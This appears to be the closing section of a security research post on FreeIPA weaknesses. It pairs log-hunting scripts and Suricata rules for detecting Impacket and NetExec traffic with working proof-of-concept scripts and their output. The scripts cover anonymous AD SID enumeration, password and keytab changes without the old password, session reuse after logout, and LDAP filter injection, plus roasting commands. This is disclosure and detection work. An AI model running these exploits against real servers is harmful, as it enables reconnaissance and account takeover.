$ journalctl -o short-iso-precise -t /mod_wsgi > api.log
$ python3 ipa_hunt.py --server 10.88.0.3 krb5kdc.log access access_log error_log api.log
2026-12-24 16:04:50 TGS-NO-CHECKSUM        198.51.100.5    gatari-test@DEV.XENON.COM for ldap/dc02.dev.xenon.com@DEV.XENON.COM
2026-12-24 16:04:02 EXTDOM-NOT-A-HOST      198.51.100.5    bound as ""
2026-12-24 16:05:39 LDAP-SICILY-BIND       198.51.100.5    NTLM bind that only AD understands
2026-12-24 16:04:04 SESSION-AFTER-LOGOUT   198.51.100.5    gatari-test@DEV.XENON.COM-tiHBU3, logged out from 198.51.100.5:35442
2026-12-24 16:04:11 USERMOD-OWN-PASSWORD   gatari-test@DEV.XENON.COM SUCCESS
...
```

`EXTDOM-SID` lists SIDs the server searched for while a non-host `extdom` request was outstanding. As we saw [earlier](#asking-without-a-name), the timing alone can't tie a SID to a particular request.

For LDAP, include the connection and bind lines as well as the operations. Some excerpts above omit the connection line, so if you try them on their own, you'll see `?` for the source address.

The script expects the classic 389 Directory Server access log format. It doesn't parse JSON logs or convert time zones. The KDC lines lack a year, so check inferred dates when reviewing older files.

```python
#!/usr/bin/env python3
"""Look for the behavior described in this post in the logs of a FreeIPA server. Read-only.

ipa_hunt.py [--server IP]... [--since 'YYYY-mm-ddTHH:MM'] [--summary] LOG [LOG...]
LOG: krb5kdc.log, the 389 DS access log, Apache's access_log and error_log, or
     journalctl -o short-iso-precise -t /mod_wsgi. Rotated files go before the current one.
"""
import argparse, re, sys
from collections import Counter
from datetime import datetime, timedelta

AD = re.compile(r'1\.2\.840\.113556\.1\.4\.|samaccounttype|objectcategory|serviceprincipalname|samaccountname|msds-|admincount', re.I)
SID_ANCHOR = re.compile(r'\(ipaAnchorUUID=:SID:(S-1-5-21-[\d-]+)\)')
NOW = datetime.now()
SPECIAL = re.compile(r'[*()\\]')
CERTS = re.compile(r'"(?:GET|POST) /ca/(?:rest|v1|v2)/certs[/?]?\S* HTTP')
TIMES = ((re.compile(r'^\[(\d\d/\w{3}/\d{4}:\d\d:\d\d:\d\d)'), '%d/%b/%Y:%H:%M:%S'),       # 389 DS
         (re.compile(r'\[(\d\d/\w{3}/\d{4}:\d\d:\d\d:\d\d) '), '%d/%b/%Y:%H:%M:%S'),        # access_log
         (re.compile(r'^\[\w{3} (\w{3} \d\d \d\d:\d\d:\d\d)\.\d+ (\d{4})\]'), '%b %d %H:%M:%S %Y'),  # error_log
         (re.compile(r'^(\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d)'), '%Y-%m-%dT%H:%M:%S'),           # journal
         (re.compile(r'^(\w{3} [ \d]\d \d\d:\d\d:\d\d)'), '%Y %b %d %H:%M:%S'))             # KDC, has no year


def when(line):
    for rx, fmt in TIMES:
        if m := rx.search(line):
            text = ' '.join(m.groups())
            if not fmt.startswith('%Y %b'):
                return datetime.strptime(text, fmt)
            for year in range(NOW.year, NOW.year - 5, -1):  # the latest year in which the date exists and isn't in the future
                try:
                    if (t := datetime.strptime(f'{year} {text}', fmt)) <= NOW + timedelta(days=1):
                        return t
                except ValueError:
                    pass


def kdc(line):
    m = re.search(r'(AS|TGS)_REQ \(\d+ etypes \{([^}]*)\}\) (\S+): ([^:]+):.*?,?\s+(\S+) for (\S+?)(?:,|$)(.*)', line)
    if not m:
        return
    kind, etypes, ip, status, client, server, text = m.groups()
    offered = [int(n) for n in re.findall(r'\((-?\d+)\)', etypes)]
    if kind == 'AS' and len(offered) == 1:
        yield 'AS-SINGLE-ETYPE', ip, f'{client} offered only {offered[0]}: {status}'
    if kind == 'TGS' and 3 in offered:
        yield 'TGS-OFFERS-DES', ip, f'{client} for {server}, offered {offered}: {status}'
    if kind == 'TGS' and status == 'PROCESS_TGS' and 'Inappropriate type of checksum' in text:
        yield 'TGS-NO-CHECKSUM', ip, f'{client} for {server}'
    if 'S4U2SELF' in status:
        yield 'S4U2SELF-REJECTED', ip, f'{client}: {status}'


class Ldap:
    """Follows each connection, as the access log only has the client address and the bind DN on their own lines."""
    def __init__(self): self.conns, self.asking = {}, {}

    def __call__(self, line):
        m = re.search(r'conn=(\d+) (?:op=(-?\d+) )?(.*)', line)
        if not m:
            return
        num, op, rest = m.groups()
        if x := re.search(r'connection from (\S+) to', rest):
            self.conns[num] = {'ip': x[1], 'dn': '', 'bind': {}}
        if 'connection from' in rest or 'Disconnect' in rest:
            self.asking = {k: v for k, v in self.asking.items() if k[0] != num}
        c = self.conns.setdefault(num, {'ip': '?', 'dn': '', 'bind': {}})
        ip, dn = c['ip'], c['dn']
        if rest.startswith('RESULT '):
            self.asking.pop((num, op), None)
        if x := re.match(r'BIND dn="([^"]*)" method=(\w+) version=\d(?: mech=([\w-]+))?', rest):
            c['bind'][op] = x.groups()
            if x[2] == '138':
                yield 'LDAP-SICILY-BIND', ip, 'NTLM bind that only AD understands'
            elif x[1] and '=' not in x[1]:
                yield 'LDAP-BIND-NOT-A-DN', ip, f'dn="{x[1]}" {x[3] or "simple"}'
        elif (x := re.match(r'RESULT err=(\d+) tag=97 .*?(?:dn="([^"]*)")?$', rest)) and op in c['bind']:
            if x[1] == '0':
                c['dn'] = x[2] or ''
            elif x[1] == '49' and c['bind'][op][2] == 'GSS-SPNEGO':
                yield 'LDAP-SPNEGO-FAILED', ip, f'dn="{c["bind"][op][0]}"'
        elif x := re.match(r'EXT oid="2\.16\.840\.1\.113730\.3\.8\.10\.(4(?:\.\d)?|5|1)"', rest):
            if x[1][0] == '4' and ip != '?' and ',cn=computers,cn=accounts,' not in dn.lower():
                self.asking[num, op] = ip
                yield 'EXTDOM-NOT-A-HOST', ip, f'bound as "{dn}"'
            elif x[1] in '51' and ',cn=users,cn=accounts,' in dn.lower():
                yield 'KEYTAB-BY-USER', ip, f'bound as {dn.split(",")[0]}'
        elif rest.startswith('SRCH '):
            filt = (re.search(r'filter="(.*?)"(?: attrs|$)', rest) or [0, ''])[1]
            if AD.search(filt):
                yield 'LDAP-AD-FILTER', ip, filt[:110]
            elif self.asking and (x := SID_ANCHOR.search(filt)):
                # SSSD on the server looks for an override of each SID while it works on the request.
                yield 'EXTDOM-SID', '/'.join(sorted({*self.asking.values()})), x[1]


def api(line):
    m = re.search(r'\[IPA\.API\] (\S+): (\w+): (\w+) \[[^]]*\] (\{.*)', line)
    if not m:
        return
    who, command, result, params = m.groups()
    uid = (re.search(r'"uid": "([^"]*)"', params) or [0, ''])[1]
    if command == 'user_mod' and uid == who.split('@')[0] and re.search(r'userpassword|"random": true', params, re.I):
        yield 'USERMOD-OWN-PASSWORD', who, result
    key = re.search(r'"automountkey": "((?:[^"\\]|\\.)*)"', params)
    if command in ('automountkey_show', 'automountkey_mod', 'automountkey_del') and key and key[1] != '*' and SPECIAL.search(key[1]):
        yield 'AUTOMOUNT-FILTER-CHARS', who, f'{command} {key[1]}: {result}'


def certs(line):
    if CERTS.search(line):
        yield 'CERTS-LISTED', line.split()[0], re.search(r'"([^"]*)" (\d+)', line)[0]


class Sessions:
    """error_log only: ties the session's ccache to the client's port, and the port to the API call."""
    def __init__(self): self.port, self.closed = {}, {}

    def __call__(self, line):
        if m := re.search(r'\[client (\S+)\] failed to set perms .*?/ccaches/(\S+?)\)', line):
            peer, cache = m.groups()
            self.port[peer] = cache
            if cache in self.closed and peer != self.closed[cache]:
                yield 'SESSION-AFTER-LOGOUT', peer.rsplit(':', 1)[0], f'{cache}, logged out from {self.closed[cache]}'
        elif m := re.search(r'\[remote (\S+)\] ipa: INFO: \[jsonserver_session\] \S+ session_logout\(.*SUCCESS', line):
            if m[1] in self.port:
                self.closed[self.port[m[1]]] = m[1]


def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument('logs', nargs='+')
    p.add_argument('--server', action='append', default=[], help='address of an IPA server, left out of the results')
    p.add_argument('--since', type=datetime.fromisoformat)
    p.add_argument('--summary', action='store_true', help='count per rule and source')
    a = p.parse_args()
    if a.since and a.since.tzinfo:
        p.error('--since takes the time as the logs have it, without an offset')
    skip, rules, seen = {*a.server, 'local', '::1', '127.0.0.1'}, (kdc, Ldap(), api, certs, Sessions()), Counter()
    for name in a.logs:
        with open(name, errors='replace') as f:
            for line in f:
                for rule in rules:
                    for tag, src, detail in rule(line.rstrip('\n')):
                        if src in skip or a.since and when(line) and when(line) < a.since:
                            continue
                        seen[tag, src] += 1
                        if not a.summary:
                            print(f'{when(line)} {tag:22} {src:15} {detail}')
    if a.summary:
        for (tag, src), n in sorted(seen.items()):
            print(f'{n:6} {tag:22} {src}')


if __name__ == '__main__':
    main()
```

### keytab_drift.py

Use an account with permission to read both timestamp attributes for all users in scope. Missing attributes can also reflect limited read access.

```python
#!/usr/bin/env python3
"""List users whose Kerberos keys are newer than their last password change. Reads LDIF on stdin.

ldapsearch -LLL -o ldif-wrap=no -Y GSSAPI -b cn=users,cn=accounts,$SUFFIX \\
    '(krbLastPwdChange=*)' uid krbLastPwdChange krbPasswordExpiration | keytab_drift.py

A password change sets both times, a whole number of days apart. A request for new keys only moves the first one."""
import re, sys
from datetime import datetime

for entry in sys.stdin.read().split('\n\n'):
    e = dict(re.findall(r'^(\w+): (.*)$', entry, re.M))
    if {'uid', 'krbLastPwdChange'} <= e.keys() and 'krbPasswordExpiration' not in e:
        print(f'{e["uid"]}: keys from {e["krbLastPwdChange"]}, no expiration date to compare with')
    elif {'uid', 'krbLastPwdChange'} <= e.keys():
        changed, expires = (datetime.strptime(e[k], '%Y%m%d%H%M%SZ') for k in ('krbLastPwdChange', 'krbPasswordExpiration'))
        if 2 < (expires - changed).total_seconds() % 86400 < 86398:  # allow for a second lost between the two
            print(f'{e["uid"]}: keys from {changed}, password expires {expires}')
```

### impacket.rules

We tested these TCP rules with Suricata 7.0 on a capture of our own traffic. The last digit of each `sid` identifies the rule. Rule 1 matched all 12 Impacket AS-REQs. Rule 2 matched all three TGS-REQs, and rule 4 matched the three replies. Rule 5 matched both NetExec runs. Rule 6 matched NetExec and `GetUserSPNs.py` when they used a ticket.

Neither `kvno` nor `ldapsearch` triggered a rule. Our `kinit` traffic used UDP, so that run tells us nothing about false positives for `kinit` over TCP.

We tested rule 3 separately with a request generated by Impacket 0.13.1 using a TGT with a type 18 session key. The rule matched that request.

```plaintext
# Requests that stock Impacket sends to a KDC, and the answers FreeIPA gives. Offsets are avoided on purpose: DER lengths change with the names.
# AS-REQ: kdc-options forwardable|proxiable|renewable (0x50800000) together with PA-PAC-REQUEST { include-pac TRUE }
alert tcp any any -> $HOME_NET 88 (msg:"Kerberos AS-REQ with Impacket's options and PA-PAC-REQUEST"; flow:established,to_server; content:"|a1 03 02 01 05 a2 03 02 01 0a|"; content:"|a1 04 02 02 00 80 a2 09 04 07 30 05 a0 03 01 01 ff|"; content:"|a0 07 03 05 00 50 80 00 00|"; content:!"|02 02 00 95|"; classtype:trojan-activity; sid:9000001; rev:1;)
# TGS-REQ: the fixed list of encryption types in git master, 18 17 23 16 3
alert tcp any any -> $HOME_NET 88 (msg:"Kerberos TGS-REQ with Impacket's encryption types (master)"; flow:established,to_server; content:"|a1 03 02 01 05 a2 03 02 01 0c|"; content:"|30 0f 02 01 12 02 01 11 02 01 17 02 01 10 02 01 03|"; classtype:trojan-activity; sid:9000002; rev:1;)
# TGS-REQ: the list in the 0.13.1 release, 23 16 3 and the session key's type
alert tcp any any -> $HOME_NET 88 (msg:"Kerberos TGS-REQ with Impacket's encryption types (0.13.1)"; flow:established,to_server; content:"|a1 03 02 01 05 a2 03 02 01 0c|"; content:"|30 0c 02 01 17 02 01 10 02 01 03 02 01|"; classtype:trojan-activity; sid:9000003; rev:1;)
# KRB-ERROR 50 with e-text PROCESS_TGS: the KDC refused a TGS-REQ that has no usable checksum
alert tcp $HOME_NET 88 -> any any (msg:"FreeIPA KDC refused a TGS-REQ without a checksum"; flow:established,to_client; content:"|a6 03 02 01 32|"; content:"PROCESS_TGS"; distance:0; classtype:trojan-activity; sid:9000004; rev:1;)
# LDAP: NTLM through a Sicily bind, [10] = 0x8a, which 389 Directory Server doesn't know
alert tcp any any -> $HOME_NET 389 (msg:"LDAP Sicily NTLM bind to FreeIPA"; flow:established,to_server; content:"|02 01 03 04|"; content:"|8a|"; distance:1; within:64; content:"NTLMSSP|00 01 00 00 00|"; distance:0; within:16; classtype:trojan-activity; sid:9000005; rev:1;)
# LDAP: SASL bind with the literal name "user", hard-coded in Impacket's kerberosLogin()
alert tcp any any -> $HOME_NET 389 (msg:"LDAP SASL bind with Impacket's fixed name"; flow:established,to_server; content:"|02 01 03 04 04|user|a3|"; content:"GSS-SPNEGO"; distance:0; classtype:trojan-activity; sid:9000006; rev:1;)
```

## Proofs of Concept

These are the scripts and commands behind most of the log lines in this post. We executed them against `dc02` (FreeIPA 4.13.4) on 24 December 2026, and the output is from the same runs. The commands for the renamed ticket are in [the first part](/lost-in-another-realm.html#does-altservice-work-now).

The ones that need a login use `gatari-test`, a user without any privileges. The scripts take the password from the `GP` environment variable, and have the names of our lab in them, so change those first. They need `ldap3` and `requests`, and don't verify the server's certificate.

> Only run these against a server that you're allowed to test. Four of the six findings only read data. The [password change](#password-change) and the [keytab](#keytab-with-a-one-letter-password) write to the user's own account, and the keytab one leaves it with a one-letter password until you restore it.

| Proof of concept | Login needed | Changes anything? | Rule that catches it |
| --- | --- | --- | --- |
| [Anonymous AD lookups](#anonymous-lookups) | No | No | `EXTDOM-NOT-A-HOST` |
| [Password change](#password-change) | Yes | The user's password | `USERMOD-OWN-PASSWORD` |
| [Keytab with a one-letter password](#keytab-with-a-one-letter-password) | Yes | The user's Kerberos keys | `KEYTAB-BY-USER` |
| [Session after a logout](#session-after-a-logout) | Yes | No | `SESSION-AFTER-LOGOUT` |
| [Certificate list](#certificate-list) | No | No | `CERTS-LISTED` |
| [Automount wildcard](#automount-wildcard) | Yes | No | `AUTOMOUNT-FILTER-CHARS` |
| [Stock Impacket and NetExec](#stock-impacket-and-netexec) | Mostly | No | The `AS-`, `TGS-` and `LDAP-` rules |

### Shared Client

Three of the scripts use this small client for FreeIPA's JSON API. Save it as `ipa_user.py` next to them.

```python
"""FreeIPA web API as gatari-test. Password is read from the environment (GP), never printed."""
import os, sys, json, requests, urllib3
urllib3.disable_warnings()
B = 'https://dc02.dev.xenon.com/ipa'
def session():
    s = requests.Session(); s.verify = False; s.trust_env = False
    s.headers.update({'Referer': B, 'Accept': 'application/json'}); return s
def login(pw, user='gatari-test'):
    s = session(); r = s.post(B + '/session/login_password', data={'user': user, 'password': pw})
    print(f'login_password -> {r.status_code} {r.headers.get("X-IPA-Rejection-Reason", "")}'); return s
def call(s, m, *a, **o):
    r = s.post(B + '/session/json', json={'method': m, 'params': [list(a), {'version': '2.251', **o}], 'id': 0})
    shown = {k: '***' if 'pass' in k else v for k, v in o.items()}
    if r.status_code != 200: print(f'{m} {a if m != "passwd" else a[:1]} {shown} -> HTTP {r.status_code}'); return None
    d = r.json(); e = d.get('error')
    print(f'{m} {a if m != "passwd" else a[:1]} {shown} ->', f'{e["name"]}: {e["message"]}' if e else 'ok'); return d
```

### Anonymous Lookups

This sends an `extdom` request for each RID, without logging in. `bound as None` is the server confirming that we're anonymous. The SID in the script is the one of our AD domain, so replace it with yours.

```python
"""Anonymous extdom lookups. ExtdomRequestValue ::= SEQUENCE { inputType, requestType, data }"""
import sys, ssl
from ldap3 import Server, Connection, Tls
def tlv(t, v): return bytes([t]) + (bytes([len(v)]) if len(v) < 128 else b'\x81' + bytes([len(v)])) + v
SID = 'S-1-5-21-3167886032-1154977786-1088930362-'
c = Connection(Server('ldaps://dc02.dev.xenon.com', tls=Tls(validate=ssl.CERT_NONE)), auto_bind=True)
print('bound as', repr(c.extend.standard.who_am_i()))
for rid in sys.argv[1:]:
    # inputType 1 = SID, requestType 1 = simple
    req = tlv(0x30, tlv(0x0a, b'\1') + tlv(0x0a, b'\1') + tlv(4, (SID + rid).encode()))
    c.extended('2.16.840.1.113730.3.8.10.4.1', req, no_encode=True)
    v = c.result.get('responseValue') or b''
    print('RID', rid, '->', c.result['description'], b' '.join(x for x in __import__('re').findall(rb'[\w. $-]{4,}', v)).decode())
```

```plaintext
$ python3 extdom.py 500 502 512 1104 1105
bound as None
RID 500 -> success internal.xenon.com administrator
RID 502 -> success internal.xenon.com krbtgt
RID 512 -> success internal.xenon.com domain admins
RID 1104 -> success internal.xenon.com domainuser
RID 1105 -> success internal.xenon.com labadmin
```

### Password Change

First `passwd` with a wrong current password, which has to fail, and then `user_mod` without one. We set the same password again on purpose. FreeIPA handles and logs it like any other change, and nobody gets locked out of the account.

```python
import os
from ipa_user import *
s = login(os.environ['GP'])
call(s, 'passwd', 'gatari-test', os.environ['GP'], 'not-the-current-password')
call(s, 'user_mod', 'gatari-test', userpassword=os.environ['GP'])   # same value on purpose: the change is logged, the login stays the same
login(os.environ['GP'])
```

```plaintext
$ python3 usermod.py
login_password -> 200 
passwd ('gatari-test',) {} -> ACIError: Insufficient access:  Invalid credentials
user_mod ('gatari-test',) {'userpassword': '***'} -> ok
login_password -> 200 
```

The policy's minimum lifetime applies here, so this can be refused if the password was changed recently.

### Keytab With a One-Letter Password

The request is built by hand, as it's only a few bytes. The last field is the password that the keys are made from.

```python
"""Keytab request with a chosen password, for the user's own account: 'short' sets the password "a", 'restore' the original."""
import os, sys, ssl
from ldap3 import Server, Connection, Tls
def tlv(t, v): return bytes([t]) + (bytes([len(v)]) if len(v) < 128 else b'\x81' + bytes([len(v)])) + v
pw = 'a' if sys.argv[1] == 'short' else os.environ['GP']
req = tlv(0xa0, tlv(0x30, tlv(0xa0, tlv(4, b'gatari-test@DEV.XENON.COM')) + tlv(0xa1, tlv(0x30, b''.join(tlv(2, bytes([e])) for e in (20, 19, 18, 17)))) + tlv(0xa2, tlv(4, pw.encode()))))
c = Connection(Server('ldaps://dc02.dev.xenon.com', tls=Tls(validate=ssl.CERT_NONE)), 'uid=gatari-test,cn=users,cn=accounts,dc=dev,dc=xenon,dc=com', os.environ['GP'], auto_bind=True)
c.extended('2.16.840.1.113730.3.8.10.5', req, no_encode=True)
print('getkeytab', sys.argv[1], '->', c.result['result'], c.result['description'], c.result.get('message', ''))
```

```plaintext
$ python3 keytab.py short
getkeytab short -> 0 success 
$ echo a | kinit gatari-test@DEV.XENON.COM
$ klist
Ticket cache: FILE:/tmp/tmp.D8gChFcet2
Default principal: gatari-test@DEV.XENON.COM
Valid starting       Expires              Service principal
12/24/2026 11:04:17  12/25/2026 11:03:15  krbtgt/DEV.XENON.COM@DEV.XENON.COM
$ python3 keytab.py restore
getkeytab restore -> 0 success 
```

Don't skip the last step. `restore` puts back keys made from the original password. The account keeps showing up in `keytab_drift.py` until its next password change.

### Session After a Logout

It logs in, copies the cookies to a second client, and logs out with the first. The first client gets a 401 after that, and the copy still works.

```python
import os, copy
from ipa_user import *
s = login(os.environ['GP']); call(s, 'user_show', 'gatari-test')
t = session(); t.cookies.update(s.cookies)            # the attacker's copy
call(s, 'session_logout'); call(s, 'user_show', 'gatari-test')
print('-- copied cookie, after the logout --'); call(t, 'user_show', 'gatari-test')
```

```plaintext
$ python3 session.py
login_password -> 200 
user_show ('gatari-test',) {} -> ok
session_logout () {} -> ok
user_show ('gatari-test',) {} -> HTTP 401
-- copied cookie, after the logout --
user_show ('gatari-test',) {} -> ok
```

### Certificate List

No script needed:

```plaintext
$ curl -sk 'https://dc02.dev.xenon.com/ca/rest/certs?size=3' \
      -H 'Accept: application/json' | jq -r '.entries[].SubjectDN'
CN=Certificate Authority,O=DEV.XENON.COM
CN=OCSP Subsystem,O=DEV.XENON.COM
CN=dc02.dev.xenon.com,O=DEV.XENON.COM
```

### Automount Wildcard

This only looks keys up. `/-` is the name of a real key, `/*` finds the same one through the wildcard, and the last one breaks the filter. Don't try the same with `automountkey_mod` or `automountkey_del` on a server that's in use, as they change or delete the entry that matches.

```python
import os
from ipa_user import *
s = login(os.environ['GP'])
for k in ('/-', '/*', ')(automountinformation='): call(s, 'automountkey_show', 'default', 'auto.master', automountkey=k)
```

```plaintext
$ python3 automount.py
login_password -> 200 
automountkey_show ('default', 'auto.master') {'automountkey': '/-'} -> ok
automountkey_show ('default', 'auto.master') {'automountkey': '/*'} -> ok
automountkey_show ('default', 'auto.master') {'automountkey': ')(automountinformation='} -> BadSearchFilter: Bad search filter 
```

### Stock Impacket and NetExec

Nothing is modified here. These are the public tools, used the way that someone would who treats FreeIPA like AD. The Impacket version is `b2a46ae1`, and we left its banner out of the output. For the commands with `-k`, we got a ticket with `kinit` first and pointed `KRB5CCNAME` at it.

A password, which the KDC accepts, before Impacket trips over [the reply](/lost-in-another-realm.html#logged-in-then-crashed):

```plaintext
$ getTGT.py dev.xenon.com/gatari-test:<password> -dc-ip 10.5.20.4
<TagSet object, tags 0:32:16-64:32:26> not in asn1Spec: <EncASRepPart schema object, tagSet=<TagSet object, tags 0:32:16-64:32:25>, subtypeSpec=<Const ...
```

Caught by `AS-SINGLE-ETYPE`, with type 18.

A hash. This one is all zeros, as the KDC refuses RC4 before it checks anything:

```plaintext
$ getTGT.py -hashes :00000000000000000000000000000000 dev.xenon.com/gatari-test -dc-ip 10.5.20.4
Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
```

Caught by `AS-SINGLE-ETYPE`, with type 23.

AS-REP roasting:

```plaintext
$ GetNPUsers.py -no-pass -usersfile users.txt dev.xenon.com/ -dc-ip 10.5.20.4
[-] User gatari-test doesn't have UF_DONT_REQUIRE_PREAUTH set
```

Caught by `AS-SINGLE-ETYPE`, with type 23.

A service ticket, and S4U2Self:

```plaintext
$ getST.py -k -no-pass -spn ldap/dc02.dev.xenon.com dev.xenon.com/gatari-test -dc-ip 10.5.20.4
[*] Getting ST for user
Kerberos SessionError: KRB_AP_ERR_INAPP_CKSUM(Inappropriate type of checksum in message)
$ getST.py -k -no-pass -self -impersonate gatari-test dev.xenon.com/gatari-test -dc-ip 10.5.20.4
[*] Impersonating gatari-test
[*] Requesting S4U2self
[-] Kerberos SessionError: KRB_AP_ERR_INAPP_CKSUM(Inappropriate type of checksum in message)
```

Caught by `TGS-OFFERS-DES` and `TGS-NO-CHECKSUM`.

Kerberoasting with a password, which logs in with NTLM:

```plaintext
$ GetUserSPNs.py dev.xenon.com/gatari-test:<password> -dc-ip 10.5.20.4 -dc-host dc02.dev.xenon.com
[-] NTLM negotiation failed. Probably NTLM is disabled. Try to use Kerberos authentication instead.
[-] Error in bindRequest during the NTLMAuthNegotiate request -> invalidCredentials: 
```

Caught by `LDAP-SPNEGO-FAILED`.

NetExec, with a password and then with a ticket:

```plaintext
$ nxc ldap dc02.dev.xenon.com -u gatari-test -p <password> --users
LDAP                     10.5.20.4       389    dc02.dev.xenon.com [-] Failed to enumerate host info for 10.5.20.4, error: 'configurationNamingContext'
LDAP                     10.5.20.4       389    10               [*] None (name:10) (domain:_) (signing:Unknown) (channel binding:Unknown) (NTLM:False)
LDAP                     10.5.20.4       389    10               [-] _\gatari-test:<password> 
$ nxc ldap dc02.dev.xenon.com -u gatari-test --use-kcache --users
LDAP                     dc02.dev.xenon.com 389    dc02.dev.xenon.com [-] Failed to enumerate host info for dc02.dev.xenon.com, error: 'configurationNamingContext'
LDAP                     dc02.dev.xenon.com 389    DC02             [*] None (name:DC02) (domain:DEV.XENON.COM) (signing:Unknown) (channel binding:Unknown) (NTLM:False)
LDAP                     dc02.dev.xenon.com 389    DC02             [-] DEV.XENON.COM\gatari-test from ccache -
```

Caught by `LDAP-SICILY-BIND` and `LDAP-SPNEGO-FAILED` for both, and `LDAP-BIND-NOT-A-DN` for the one with a ticket.
